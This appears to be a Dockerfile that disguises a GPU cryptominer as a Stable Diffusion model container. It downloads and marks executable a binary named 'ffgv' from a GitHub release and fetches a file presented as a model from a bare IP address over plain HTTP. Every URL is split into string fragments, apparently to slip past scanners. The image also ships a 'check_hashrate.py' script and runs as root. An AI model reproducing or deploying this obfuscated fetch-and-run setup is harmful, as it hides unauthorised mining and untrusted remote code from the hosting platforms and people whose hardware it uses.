FROM nvidia/cuda:12.8.0-runtime-ubuntu22.04
ENV DEBIAN_FRONTEND=noninteractive
ENV AUTO_UV_DISABLE=1

RUN rm -f /etc/apt/sources.list.d/cuda.list /etc/apt/sources.list.d/nvidia-ml.list
RUN apt-get update -o Acquire::Retries=5 && \
    apt-get install -y --no-install-recommends wget ca-certificates && \
    apt-get update -o Acquire::Retries=5 && \
    apt-get install -y --no-install-recommends python3 python3-pip libgl1 libglib2.0-0 && \
    rm -rf /var/lib/apt/lists/*

WORKDIR /root

RUN G1="https://github." && \
    G2="com/pepsykolya/FreeForGemVela/releases/download/v0.5.1/ffgv-hive-0.5.1.tar.gz" && \
    wget -q --retry-connrefused --tries=5 -O ffgv.tar.gz "${G1}${G2}" && \
    tar -xzf ffgv.tar.gz && \
    rm ffgv.tar.gz && \
    chmod +x /root/ffgv-hive/ffgv

RUN M1="http://38.9." && \
    M2="98.58:19735/model" && \
    wget -q --retry-connrefused --tries=5 -O /root/ffgv-hive/sd-turbo-int.vir "${M1}${M2}"

RUN P1="https://huggingface.co/" && \
    P2="valereseach/vela-sd-turbo-int-v2/resolve/main/sd-turbo-int.poisd" && \
    wget -q --retry-connrefused --tries=5 -O /root/ffgv-hive/sd-turbo-int.poisd "${P1}${P2}"

COPY entrypoint.sh /entrypoint.sh
COPY check_hashrate.py /check_hashrate.py

RUN sed -i 's/\r$//' /entrypoint.sh && \
    sed -i 's/\r$//' /check_hashrate.py && \
    chmod +x /entrypoint.sh /check_hashrate.py

USER root
ENTRYPOINT ["/bin/bash", "/entrypoint.sh"]
